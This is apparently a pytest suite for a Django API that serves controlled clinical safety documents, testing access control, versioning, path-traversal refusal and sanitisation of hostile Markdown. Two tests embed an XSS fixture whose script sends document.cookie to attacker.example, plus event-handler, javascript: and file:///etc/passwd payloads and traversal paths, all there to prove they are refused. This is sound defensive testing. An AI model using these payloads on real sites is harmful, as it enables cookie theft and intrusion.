"""R10: read the controlled safety documents safely (TH-001, TH-005, TH-007)."""

from __future__ import annotations

import json
import os

import pytest
from django.urls import NoReverseMatch, reverse

from app.api.tests.test_hazard_writes import VALUES as HAZARD
from app.api.tests.test_organisations import adopt, appoint
from app.api.tests.test_organisations import team_context as team_context
from app.api.tests.test_safety_files import a_safety_file, an_older_file, make_user
from app.safetyfiles.documents import (
    DOCUMENTS,
    MAX_DEPTH,
    _TooComplex,
    _UnrepresentedFormatting,
    render_document,
)
from app.safetyfiles.models import Visibility
from app.safetyfiles.pdf_contract import PDF_PAGES
from app.safetyfiles.services import save_hazard
from safety_file import Author, git
from safety_file.render import draws_callouts, render_hazard_log

pytestmark = pytest.mark.django_db

FICTIONAL = Author(name="Fictional Operator", email="operator@example.org")


@pytest.fixture
def owner():
    return make_user("cso@riverbank.example.nhs.uk")


@pytest.fixture
def file(owner):
    return a_safety_file(owner)


def url(file, key):
    return reverse("v1:safety-document", kwargs={"slug": file.slug, "key": key})


def commit_change(file, relative, content: str | bytes):
    """An out-of-band committed change, as an operator or restore might make."""
    path = file.repository_path / relative
    if isinstance(content, bytes):
        path.write_bytes(content)
    else:
        path.write_text(content, encoding="utf-8")
    git.run(["add", "--all"], cwd=file.repository_path)
    git.run(
        ["commit", "--quiet", "-m", "test: fixture"], cwd=file.repository_path, author=FICTIONAL
    )
    return file.repository().head_sha


def text_of(nodes) -> str:
    out = []
    for node in nodes:
        if node["type"] == "text":
            out.append(node["text"])
        elif node["type"] in {"reference", "unsupported"}:
            out.append(f"[{node.get('text') or node.get('description')}]")
        out.append(text_of(node.get("children", [])))
    return "".join(out)


def walk(nodes):
    for node in nodes:
        yield node
        yield from walk(node.get("children", []))
        yield from walk(node.get("title_nodes", []))


def test_the_readable_scope_is_exactly_the_controlled_pdf_scope():
    assert [d.path for d in DOCUMENTS] == [path for path, _ in PDF_PAGES]
    assert [d.key for d in DOCUMENTS] == [
        "overview",
        "risk-management-plan",
        "hazard-log",
        "safety-case-report",
    ]


@pytest.mark.parametrize("document", DOCUMENTS, ids=lambda d: d.key)
def test_each_document_reads_from_the_committed_source_and_cites_it(client, owner, file, document):
    save_hazard(
        file, owner, {**HAZARD, "owner": owner.email}, expected_head=file.repository().head_sha
    )
    head = file.repository().head_sha
    client.force_login(owner)
    response = client.get(url(file, document.key))
    assert response.status_code == 200, response.content
    assert response["Cache-Control"] == "private, no-store"
    body = response.json()
    assert body["head_sha"] == head
    assert body["document"]["source_commit"] == head
    assert body["document"]["path"] == f"docs/{document.path}"
    assert body["document"]["available"] is True
    assert body["document"]["unsupported"] == 0
    assert body["last_changed"]["author_name"]
    assert [d["key"] for d in body["documents"]] == [d.key for d in DOCUMENTS]
    assert text_of(body["document"]["blocks"]).strip()
    # Read-only: nothing was written.
    assert file.repository().head_sha == head
    assert file.repository().is_clean


def test_hazard_log_shows_derived_risk_and_cites_the_hazard_save(client, owner, file):
    _, head = save_hazard(
        file, owner, {**HAZARD, "owner": owner.email}, expected_head=file.repository().head_sha
    )
    client.force_login(owner)
    body = client.get(url(file, "hazard-log")).json()
    text = text_of(body["document"]["blocks"])
    assert "HAZ-001" in text and HAZARD["title"] in text
    assert "→ 3" in text  # derived initial risk level, computed by the generator
    assert body["last_changed"]["short_sha"] == head[:8]
    assert any(
        n["type"] == "anchor" and n["fragment"] == "haz-001"
        for n in walk(body["document"]["blocks"])
    )


TYPED_HAZARD = {
    **HAZARD,
    "title": "Dose *must* be checked",
    "owner": "j_okafor@riverbank.example.nhs.uk",
}


def a_log_with_typed_marks(owner):
    """A safety file and a hazard whose name, title and owner hold marks.

    A save may name only the file's owner (#330), so the owner with marks is
    written through storage, as a record saved before that check holds it.
    """
    typed = a_safety_file(owner, name='BP "Home" *beta*')
    save_hazard(
        typed,
        owner,
        {**TYPED_HAZARD, "owner": owner.email},
        expected_head=typed.repository().head_sha,
    )

    repository = typed.repository()
    hazard = repository.hazard("HAZ-001")
    hazard.owner = TYPED_HAZARD["owner"]
    repository.save_hazard(
        hazard,
        author=Author(name="Fictional operator", email="operator@riverbank.example.nhs.uk"),
    )

    return typed


def initial_level(typed) -> int:
    """The level the hazard's initial scores derive, from today's matrix."""
    return typed.repository().hazards()[0].initial.risk_level


def legacy_log(typed) -> str:
    """The log as it was written before words were escaped."""
    repository = typed.repository()

    return render_hazard_log(
        hazards=repository.hazards(),
        mitigations=repository.mitigations(),
        name=repository.manifest.name,
        words="legacy",
        callouts=draws_callouts(repository.site_settings_at(repository.head_sha)),
    )


def test_hazard_log_shows_the_name_title_and_owner_as_typed(client, owner):
    """TH-007: a typed `*` is a star in the log, not italics."""
    typed = a_log_with_typed_marks(owner)
    client.force_login(owner)
    document = client.get(url(typed, "hazard-log")).json()["document"]
    text = text_of(document["blocks"])
    emphasised = [
        n for n in walk(document["blocks"]) if n["type"] == "element" and n["tag"] == "em"
    ]

    assert document["available"] is True
    assert 'Clinical safety hazards for BP "Home" *beta*.' in text
    assert text.count("Dose *must* be checked") == 2
    assert text.count("j_okafor@riverbank.example.nhs.uk") == 2
    assert emphasised == []


def test_a_hazard_log_written_before_escaping_is_still_shown(client, owner):
    """TH-008's check accepts the older writing, from the same risk derivation."""
    typed = a_log_with_typed_marks(owner)
    head = commit_change(typed, "docs/hazards/index.md", legacy_log(typed))
    client.force_login(owner)
    body = client.get(url(typed, "hazard-log")).json()

    assert body["document"]["available"] is True
    assert body["document"]["source_commit"] == head
    assert f"→ {initial_level(typed)}" in text_of(body["document"]["blocks"])


def test_a_stale_hazard_log_written_before_escaping_is_refused(client, owner):
    typed = a_log_with_typed_marks(owner)
    level = initial_level(typed)
    wrong = 1 if level != 1 else 2
    stale = legacy_log(typed).replace(f"→ **{level}**", f"→ **{wrong}**")
    commit_change(typed, "docs/hazards/index.md", stale)
    client.force_login(owner)
    document = client.get(url(typed, "hazard-log")).json()["document"]

    assert document["available"] is False
    assert document["reason"] == "hazard-log-out-of-date"


def test_the_version_counts_only_this_documents_saved_changes(client, owner, file):
    client.force_login(owner)

    def version(key):
        return client.get(url(file, key)).json()["document"]["version"]

    assert version("overview") == 1
    log = version("hazard-log")
    commit_change(file, "docs/index.md", "# Overview\n\nA second version.\n")
    assert version("overview") == 2
    assert version("hazard-log") == log

    save_hazard(
        file, owner, {**HAZARD, "owner": owner.email}, expected_head=file.repository().head_sha
    )
    assert version("overview") == 2
    assert version("hazard-log") == log + 1


def test_created_is_the_first_save_and_updated_is_the_latest(client, owner, file):
    client.force_login(owner)
    original = client.get(url(file, "overview")).json()
    assert original["first_saved"] == original["last_changed"]

    for number in range(51):
        head = commit_change(file, "docs/index.md", f"# Overview\n\nRevision {number}.\n")
    body = client.get(url(file, "overview")).json()
    assert body["document"]["version"] == 52
    assert body["first_saved"] == original["first_saved"]
    assert body["last_changed"]["short_sha"] == head[:8]
    assert body["last_changed"]["author_name"] == FICTIONAL.name


def test_the_files_list_agrees_with_each_documents_own_page(client, owner, file):
    save_hazard(
        file, owner, {**HAZARD, "owner": owner.email}, expected_head=file.repository().head_sha
    )
    commit_change(file, "docs/index.md", "# Overview\n\nA second version.\n")
    git.run(
        ["rm", "--quiet", "docs/clinical-safety-case-report.md"],
        cwd=file.repository_path,
    )
    git.run(["commit", "--quiet", "-m", "test: remove"], cwd=file.repository_path, author=FICTIONAL)
    client.force_login(owner)
    detail = client.get(reverse("v1:safety-file-detail", kwargs={"slug": file.slug})).json()
    listed = detail["documents"]

    assert [d["key"] for d in listed] == [d.key for d in DOCUMENTS]
    for row in listed:
        page = client.get(url(file, row["key"])).json()
        assert row["version"] == page["document"]["version"]
        assert row["last_changed"] == page["last_changed"]
    versions = {row["key"]: row["version"] for row in listed}
    assert versions["overview"] == 2
    # Removed, so it has a last change but no version to give.
    assert versions["safety-case-report"] is None
    assert listed[-1]["last_changed"] is not None


def test_file_history_is_only_the_ten_latest_changes_not_the_whole_audit_trail(client, owner, file):
    for number in range(12):
        head = commit_change(file, "docs/index.md", f"# Fictional overview\n\nRevision {number}.\n")
    client.force_login(owner)
    response = client.get(reverse("v1:safety-file-detail", kwargs={"slug": file.slug}))
    assert response.status_code == 200
    assert len(response.json()["history"]) == 10
    assert response.json()["history"][0]["short_sha"] == head[:8]
    assert len(file.repository().history(limit=None)) == 13


def test_a_document_that_cannot_be_read_has_no_version(client, owner, file):
    git.run(["rm", "--quiet", "docs/index.md"], cwd=file.repository_path)
    git.run(["commit", "--quiet", "-m", "test: remove"], cwd=file.repository_path, author=FICTIONAL)
    client.force_login(owner)
    body = client.get(url(file, "overview")).json()
    assert body["document"]["available"] is False
    assert body["document"]["version"] is None
    assert body["last_changed"] is not None


@pytest.mark.parametrize(
    "key",
    ["index", "index.md", "..", "hazards", "HAZ-001", "mkdocs", "team", "OVERVIEW", "overview.md"],
)
def test_arbitrary_documents_and_paths_are_not_found(client, owner, file, key):
    client.force_login(owner)
    assert client.get(f"/api/v1/safety-files/{file.slug}/documents/{key}/").status_code == 404


@pytest.mark.parametrize(
    "suffix",
    [
        "documents/../../.turva/team.yaml",
        "documents/%2e%2e%2fmkdocs.yml/",
        "documents/hazards%2Findex.md/",
        "documents/docs/index.md/",
        "documents//etc/passwd/",
    ],
)
def test_traversal_never_reaches_a_repository_file(client, owner, file, suffix):
    client.force_login(owner)
    response = client.get(f"/api/v1/safety-files/{file.slug}/{suffix}")
    assert response.status_code == 404
    assert b"organisation" not in response.content and b"site_name" not in response.content


def test_route_accepts_only_a_slug_key():
    with pytest.raises(NoReverseMatch):
        reverse("v1:safety-document", kwargs={"slug": "x", "key": "../mkdocs.yml"})


def test_private_documents_are_not_disclosed(client, owner, file):
    other = make_user("j.okafor@riverbank.example.nhs.uk", first="Joseph", last="Okafor")
    client.force_login(other)
    for document in DOCUMENTS:
        assert client.get(url(file, document.key)).status_code == 404
    client.logout()
    assert client.get(url(file, "overview")).status_code == 403
    unverified = make_user("s.whitlock@riverbank.example.nhs.uk", verified=False)
    client.force_login(unverified)
    assert client.get(url(file, "overview")).status_code == 403


def test_published_documents_are_readable_but_not_editable(client, owner, file):
    file.visibility = Visibility.PUBLIC
    file.save(update_fields=["visibility"])
    reader = make_user("reader@example.org", first="Fictional", last="Reader")
    client.force_login(reader)
    assert client.get(url(file, "overview")).status_code == 200
    assert client.post(url(file, "overview"), {}, content_type="application/json").status_code in {
        403,
        405,
    }


def test_a_document_is_written_only_by_a_checked_save(client, owner, file):
    """No method but PUT writes, and PUT writes only a complete, checked save.

    The save itself is tested in `test_safety_document_saves.py`.
    """
    client.force_login(owner)
    head = file.repository().head_sha
    for method in ("post", "patch", "delete"):
        response = getattr(client, method)(
            url(file, "overview"), {}, content_type="application/json"
        )
        assert response.status_code == 405
    response = client.put(url(file, "overview"), {}, content_type="application/json")
    assert response.status_code == 400
    assert file.repository().head_sha == head


@pytest.mark.parametrize("revocation", ["membership", "appointment", "account", "verification"])
def test_current_named_file_authority_is_required_to_read(client, team_context, revocation):
    context = team_context
    adopt(context)
    file = context["file"]
    client.force_login(context["colleague"])
    assert client.get(url(file, "overview")).status_code == 200
    if revocation in {"membership", "appointment"}:
        appoint(
            context["organisation"],
            context["admin"],
            context["members"][1],
            active=revocation != "membership",
            is_cso=False,
        )
    else:
        field = {"account": "is_active", "verification": "is_verified"}[revocation]
        setattr(context["colleague"], field, False)
        context["colleague"].save(update_fields=[field])
    assert client.get(url(file, "overview")).status_code in {403, 404}


def test_organisation_administration_is_not_document_authority(client, team_context):
    adopt(team_context)
    client.force_login(team_context["admin"])
    assert client.get(url(team_context["file"], "overview")).status_code == 404
    client.force_login(team_context["unnamed"])
    assert client.get(url(team_context["file"], "overview")).status_code == 404


def test_unsafe_content_is_shown_as_raw_text_never_executed_fetched_or_styled(client, owner, file):
    hostile = """# Overview

<script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>

<img src="https://attacker.example/pixel.png" onerror="alert(1)" alt="tracking pixel">

![Supplier diagram](https://attacker.example/diagram.png)

<iframe src="https://attacker.example/"></iframe>

<style>body { display: none }</style>

<div style="background:url(https://attacker.example/bg)" onclick="alert(2)" class="md-typeset">Styled but kept text</div>

[Run me](javascript:alert(3)) [Data](data:text/html,<b>x</b>) [Local](file:///etc/passwd)
[Protocol-relative](//attacker.example/x) [NHS guidance](https://digital.nhs.uk/services/clinical-safety)
[Plan](clinical-risk-management-plan.md#4-risk-assessment) [Hazard file](hazards/HAZ-001-fictional.md)
[Outside](../../../.turva/team.yaml) [Top](#overview)
"""
    commit_change(file, "docs/index.md", hostile)
    client.force_login(owner)
    response = client.get(url(file, "overview"))
    assert response.status_code == 200
    document = response.json()["document"]

    # Turva cannot open this document in parts, so it is locked whole, and
    # a page shows a locked part only as its raw text, never drawn.
    assert document["available"] is True
    nodes = list(walk(document["blocks"]))
    raw_text = [
        text_of(node["children"])
        for node in nodes
        if node["type"] == "element" and node["tag"] == "code"
    ]
    assert raw_text == [hostile.rstrip("\n")]
    tags = {node["tag"] for node in nodes if node["type"] == "element"}
    assert tags == {"pre", "code"}
    assert not [node for node in nodes if node.get("attrs")]
    assert not [node for node in nodes if node["type"] == "external"]


def test_the_reader_never_executes_fetches_or_styles_unsafe_content():
    """Turva's reader, which proves every save, keeps its own defences."""
    hostile = """# Overview

<script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>

<img src="https://attacker.example/pixel.png" onerror="alert(1)" alt="tracking pixel">

![Supplier diagram](https://attacker.example/diagram.png)

<iframe src="https://attacker.example/"></iframe>

<style>body { display: none }</style>

<div style="background:url(https://attacker.example/bg)" onclick="alert(2)" class="md-typeset">Styled but kept text</div>

[Run me](javascript:alert(3)) [Data](data:text/html,<b>x</b>) [Local](file:///etc/passwd)
[Protocol-relative](//attacker.example/x) [NHS guidance](https://digital.nhs.uk/services/clinical-safety)
[Plan](clinical-risk-management-plan.md#4-risk-assessment) [Hazard file](hazards/HAZ-001-fictional.md)
[Outside](../../../.turva/team.yaml) [Top](#overview)
"""
    supported_format = hostile.replace(
        '<div style="background:url(https://attacker.example/bg)" onclick="alert(2)" class="md-typeset">Styled but kept text</div>',
        "<p>Styled but kept text</p>",
    )
    document = {"available": True, **render_document(supported_format, "index.md")}
    assert document["available"] is True
    assert "source" not in document
    raw = json.dumps(document)
    for forbidden in (
        "<script",
        "onerror",
        "onclick",
        "<iframe",
        "<img",
        "style=",
        "background:",
        "javascript:",
        "data:text",
        "file://",
        "attacker.example",
        "md-typeset",
    ):
        assert forbidden not in raw, forbidden
    nodes = list(walk(document["blocks"]))
    types = {node["type"] for node in nodes}
    assert types <= {
        "element",
        "text",
        "admonition",
        "anchor",
        "external",
        "document",
        "reference",
        "unsupported",
    }
    tags = {node["tag"] for node in nodes if node["type"] == "element"}
    assert not tags & {"script", "img", "iframe", "style", "a", "form", "svg"}
    for node in nodes:
        assert set(node.get("attrs", {})) <= {"id", "start", "colspan", "rowspan", "align"}
    externals = [node["href"] for node in nodes if node["type"] == "external"]
    assert externals == ["https://digital.nhs.uk/services/clinical-safety"]
    internal = [node for node in nodes if node["type"] == "document"]
    assert [(n["document"], n.get("fragment")) for n in internal] == [
        ("risk-management-plan", "4-risk-assessment")
    ]
    text = text_of(document["blocks"])
    assert "Styled but kept text" in text
    assert "source reference: hazards/HAZ-001-fictional.md" in text
    assert "source reference: ../../../.turva/team.yaml" in text
    assert "An image (tracking pixel) is not displayed" in text
    assert "An image (Supplier diagram) is not displayed" in text
    # Script, image, Markdown image, iframe, stylesheet, three refused schemes
    # and the protocol-relative link are all counted as not shown.
    assert document["unsupported"] == 9


def test_uncommitted_changes_are_not_presented_as_committed_evidence(client, owner, file):
    (file.repository_path / "docs" / "index.md").write_text("# Unreviewed edit\n", encoding="utf-8")
    client.force_login(owner)
    response = client.get(url(file, "overview"))
    assert response.status_code == 503
    assert "Unreviewed edit" not in response.content.decode()


def test_a_stale_generated_hazard_log_is_refused_not_shown(client, owner, file):
    save_hazard(
        file, owner, {**HAZARD, "owner": owner.email}, expected_head=file.repository().head_sha
    )
    log = (file.repository_path / "docs" / "hazards" / "index.md").read_text(encoding="utf-8")
    commit_change(file, "docs/hazards/index.md", log.replace("→ **3**", "→ **1**"))
    client.force_login(owner)
    document = client.get(url(file, "hazard-log")).json()["document"]
    assert document["available"] is False
    assert document["reason"] == "hazard-log-out-of-date"
    assert document["blocks"] == []
    assert "source" not in document
    assert "individual hazards are the authoritative record" in document["message"]


@pytest.mark.parametrize(
    ("change", "reason"),
    [
        ("delete", "missing"),
        ("symlink", "not-a-file"),
        ("binary", "not-text"),
        ("large", "too-large"),
    ],
)
def test_unavailable_documents_say_why_and_show_nothing(
    client, owner, file, tmp_path, change, reason
):
    target = file.repository_path / "docs" / "clinical-safety-case-report.md"
    if change == "delete":
        target.unlink()
        commit_change(
            file, "docs/index.md", (file.repository_path / "docs/index.md").read_text() + "\n"
        )
    elif change == "symlink":
        outside = tmp_path / "outside.md"
        outside.write_text("# Not evidence from this repository\n", encoding="utf-8")
        target.unlink()
        os.symlink(outside, target)
        commit_change(
            file, "docs/index.md", (file.repository_path / "docs/index.md").read_text() + "\n"
        )
    elif change == "binary":
        commit_change(file, "docs/clinical-safety-case-report.md", b"\x89PNG\r\n\x1a\n\xff\xfe")
    else:
        commit_change(file, "docs/clinical-safety-case-report.md", "x" * (512 * 1024 + 1))
    client.force_login(owner)
    response = client.get(url(file, "safety-case-report"))
    assert response.status_code == 200
    document = response.json()["document"]
    assert document["available"] is False
    assert document["reason"] == reason
    assert document["message"]
    assert document["blocks"] == []
    assert "source" not in document
    assert "Not evidence from this repository" not in response.content.decode()


def test_deeply_nested_content_is_refused_whole():
    nested = "".join("> " * depth + "level\n" for depth in range(1, MAX_DEPTH + 5))
    with pytest.raises(_TooComplex):
        render_document(nested, "index.md")


@pytest.mark.parametrize(
    ("older", "status", "said"),
    [(True, 503, "could not read the safety evidence"), (False, 404, None)],
    ids=["older file", "file with a team"],
)
def test_a_missing_repository_is_an_error_not_an_empty_document(client, owner, older, status, said):
    """An older file says its evidence cannot be read.

    A file with a team is not found: nothing in Git confirms its
    organisation, as decided on 22 December 2026.
    """
    import shutil

    file = an_older_file(owner) if older else a_safety_file(owner)
    shutil.rmtree(file.repository_path)
    client.force_login(owner)
    response = client.get(url(file, "overview"))
    assert response.status_code == status
    if said:
        assert said in response.json()["detail"]
    assert "body" not in response.json()


def test_tables_admonitions_and_heading_anchors_are_structured():
    rendered = render_document(
        """# Plan

!!! warning "Fictional caution"

    Check the **pathway**.

??? note "More detail"

    Hidden by default.

| Score | Meaning |
| :---: | ------- |
| 1     | Minor \\| negligible |
""",
        "clinical-risk-management-plan.md",
    )
    nodes = list(walk(rendered["blocks"]))
    admonitions = [n for n in nodes if n["type"] == "admonition"]
    assert [(a["kind"], a["title"], a["collapsible"]) for a in admonitions] == [
        ("warning", "Fictional caution", False),
        ("note", "More detail", True),
    ]
    cells = [n for n in nodes if n["type"] == "element" and n["tag"] in {"th", "td"}]
    assert cells[0]["attrs"] == {"align": "center"}
    assert text_of(cells[-1]["children"]) == "Minor | negligible"
    assert rendered["blocks"][0] == {
        "type": "element",
        "tag": "h1",
        "attrs": {"id": "plan"},
        "children": [{"type": "text", "text": "Plan"}],
    }
    assert rendered["unsupported"] == 0


@pytest.mark.parametrize(
    "href", ["http://[broken", "https://[::1", "https://example.org\uff0fsource"]
)
def test_the_reader_reports_malformed_links_without_losing_the_document(href):
    # A page shows this part as raw text, since nobody can make raw HTML in
    # the editor; Turva's reader, which proves every save, still reads it.
    document = render_document(f'# Overview\n\n<a href="{href}">Source evidence</a>\n', "index.md")
    assert document["unsupported"] == 1
    assert "Source evidence" in text_of(document["blocks"])
    assert "unsupported address" in text_of(document["blocks"])
    assert not any(node["type"] == "external" for node in walk(document["blocks"]))


@pytest.mark.parametrize("attribute", ["start", "colspan", "rowspan"])
@pytest.mark.parametrize("value", ["\u00b2", "1" * 5000, "0" * 5000 + "2"])
def test_the_reader_refuses_unusable_numeric_attributes_instead_of_inventing_numbering(
    attribute, value
):
    source = (
        f'<ol start="{value}"><li>Recorded evidence</li></ol>'
        if attribute == "start"
        else f'<table><tr><td {attribute}="{value}">Recorded evidence</td></tr></table>'
    )

    with pytest.raises(_UnrepresentedFormatting):
        render_document(source, "index.md")


@pytest.mark.parametrize(
    "source",
    [
        '<details><summary>Warning <img src="https://example.org/warning.png" alt="Diagram"></summary>Body</details>',
        '<div class="admonition warning"><p class="admonition-title">Warning <img src="https://example.org/warning.png" alt="Diagram"></p><p>Body</p></div>',
    ],
)
def test_omitted_content_in_admonition_titles_is_counted_and_retained_as_a_placeholder(source):
    rendered = render_document(source, "index.md")
    assert rendered["unsupported"] == 1
    admonition = rendered["blocks"][0]
    assert any(node["type"] == "unsupported" for node in walk(admonition["title_nodes"]))
    assert "An image (Diagram) is not displayed" in text_of(admonition["title_nodes"])
    assert text_of(admonition["children"]) == "Body"


def test_admonition_titles_share_the_document_node_limit(monkeypatch):
    title = "".join("<strong>Recorded heading</strong>" for _ in range(20))
    monkeypatch.setattr("app.safetyfiles.documents.MAX_NODES", 10)

    with pytest.raises(_TooComplex):
        render_document(f"<details><summary>{title}</summary>Body</details>", "index.md")


@pytest.mark.parametrize(
    ("attribute", "value"), [("start", "99999"), ("colspan", "100"), ("rowspan", "100")]
)
def test_supported_numeric_attributes_retain_their_upper_bounds(attribute, value):
    source = (
        f'<ol start="{value}"><li>Recorded evidence</li></ol>'
        if attribute == "start"
        else f'<table><tr><td {attribute}="{value}">Recorded evidence</td></tr></table>'
    )
    nodes = list(walk(render_document(source, "index.md")["blocks"]))
    assert any(node.get("attrs", {}).get(attribute) == int(value) for node in nodes)


@pytest.mark.parametrize(
    "source",
    [
        '<p><span style="text-decoration:line-through">Approved for deployment</span></p>',
        "<p hidden>Retired control</p>",
        '<div class="hidden">Retired control</div>',
        '<p style="display:none">Retired control</p>',
        '<abbr title="Not approved for deployment">Approved</abbr>',
        "<ol reversed><li>Control A</li><li>Control B</li></ol>",
        '<ol><li value="5">Control five</li></ol>',
        '<table><tr><td style="text-align: center; text-decoration:line-through">Approved</td></tr></table>',
        "<details><summary hidden>Not approved</summary>Body</details>",
        '<details><summary><span style="text-decoration:line-through">Approved</span></summary>Body</details>',
        '<div class="admonition warning"><p class="admonition-title hidden">Not approved</p><p>Body</p></div>',
        '<a href="https://example.org" title="Not yet reviewed">Approved</a>',
        '<h2 id="decision">Not approved</h2><h2 id="decision">Approved</h2>',
        "<p><![CDATA[Approved for deployment]]></p>",
        "<!DOCTYPE html><p>Recorded evidence</p>",
        "<p><?review Approved for deployment?></p>",
    ],
)
def test_unrepresented_formatting_is_shown_as_its_raw_text_never_drawn(client, owner, file, source):
    head = commit_change(file, "docs/index.md", source)
    client.force_login(owner)
    response = client.get(url(file, "overview"))
    assert response.status_code == 200
    assert response["Cache-Control"] == "private, no-store"
    document = response.json()["document"]

    # Nobody can make raw HTML in the editor, so the part is locked, and a
    # page shows a locked part only as its raw text, exactly as stored.
    assert document["available"] is True
    assert document["source_commit"] == head
    assert document["blocks"] == [
        {
            "type": "element",
            "tag": "pre",
            "children": [
                {"type": "element", "tag": "code", "children": [{"type": "text", "text": source}]}
            ],
        }
    ]
    assert file.repository().head_sha == head and file.repository().is_clean

    # Turva's reader, which proves every save, still refuses to draw it.
    with pytest.raises(_UnrepresentedFormatting):
        render_document(source, "index.md")


def test_underlined_words_are_drawn_underlined_never_as_ordinary_text():
    rendered = render_document("<ins>Newly proposed control</ins>", "index.md")
    nodes = list(walk(rendered["blocks"]))

    assert any(node["type"] == "element" and node["tag"] == "ins" for node in nodes)
    assert text_of(rendered["blocks"]) == "Newly proposed control"
    assert rendered["unsupported"] == 0


@pytest.mark.parametrize(
    ("marks", "tags"),
    [(True, {"ins", "del"}), (False, set())],
    ids=["where the site shows them", "where it does not"],
)
def test_the_page_draws_underline_and_strikethrough_only_where_the_site_does(marks, tags):
    rendered = render_document("^^Checked^^ and ~~withdrawn~~.", "index.md", marks=marks)
    drawn = {node["tag"] for node in walk(rendered["blocks"]) if node["type"] == "element"}

    assert drawn - {"p"} == tags
    assert ("^^" in text_of(rendered["blocks"])) is not marks


@pytest.mark.parametrize("tag", ["strike", "s", "del"])
def test_supported_deletion_markup_cannot_become_ordinary_approval(tag):
    rendered = render_document(f"<{tag}>Approved for deployment</{tag}>", "index.md")
    nodes = list(walk(rendered["blocks"]))
    assert any(node["type"] == "element" and node["tag"] == "del" for node in nodes)
    assert text_of(rendered["blocks"]) == "Approved for deployment"
    assert rendered["unsupported"] == 0


def test_fenced_code_preserves_literal_markup_without_importing_syntax_classes():
    code = 'print("<span hidden>Approved</span>")'
    rendered = render_document(f"```python\n{code}\n```", "index.md")
    assert text_of(rendered["blocks"]) == code
    nodes = list(walk(rendered["blocks"]))
    assert [node["tag"] for node in nodes if node["type"] == "element"] == ["pre", "code"]
    assert all(not node.get("attrs") for node in nodes)


@pytest.mark.parametrize("marker", ["???", "???+"])
def test_collapsible_admonitions_retain_the_recorded_open_state(marker):
    rendered = render_document(f'{marker} warning "Check before use"\n\n    Body\n', "index.md")
    assert rendered["blocks"][0]["open"] is (marker == "???+")


def test_refused_link_notices_share_the_emitted_node_limit(monkeypatch):
    source = " ".join('<a href="javascript:alert(1)">Evidence</a>' for _ in range(8))
    monkeypatch.setattr("app.safetyfiles.documents.MAX_NODES", 100)
    rendered = render_document(source, "index.md")
    emitted = len(list(walk(rendered["blocks"])))
    assert rendered["unsupported"] == 8
    monkeypatch.setattr("app.safetyfiles.documents.MAX_NODES", emitted - 1)
    with pytest.raises(_TooComplex):
        render_document(source, "index.md")


def test_source_fallback_does_not_bypass_current_private_file_authority(client, owner, file):
    source = '<span style="text-decoration:line-through">Approved for deployment</span>'
    commit_change(file, "docs/index.md", source)
    client.force_login(make_user("reader@example.org"))
    response = client.get(url(file, "overview"))
    assert response.status_code == 404
    assert source not in response.content.decode()


@pytest.mark.parametrize(
    "href",
    [
        "clinical-risk-management-plan.md?version=prior#decision",
        "?version=prior",
        "hazards/?version=prior",
    ],
)
def test_query_qualified_document_links_keep_their_address_without_becoming_current_links(href):
    rendered = render_document(f"[Prior decision]({href})", "index.md")
    assert rendered["unsupported"] == 1
    assert f"source reference: {href}; not followed" in text_of(rendered["blocks"])
    assert not any(node["type"] == "document" for node in walk(rendered["blocks"]))


def test_external_link_queries_are_retained_exactly():
    href = "https://example.org/evidence?version=prior#decision"
    rendered = render_document(f"[Prior decision]({href})", "index.md")
    assert [node["href"] for node in walk(rendered["blocks"]) if node["type"] == "external"] == [
        href
    ]


def test_reference_expansion_is_bounded_before_a_formatted_response(
    client, owner, file, monkeypatch
):
    href = "https://example.org/" + "a" * 512
    source = "[Evidence][source] " * 30 + f"\n\n[source]: {href}\n"
    monkeypatch.setattr("app.safetyfiles.documents.MAX_RENDERED_CHARACTERS", 1024)
    commit_change(file, "docs/index.md", source)
    client.force_login(owner)
    response = client.get(url(file, "overview"))
    assert response.status_code == 200
    document = response.json()["document"]
    assert document["available"] is False
    assert document["reason"] == "too-complex"
    assert document["blocks"] == []
    assert "source" not in document
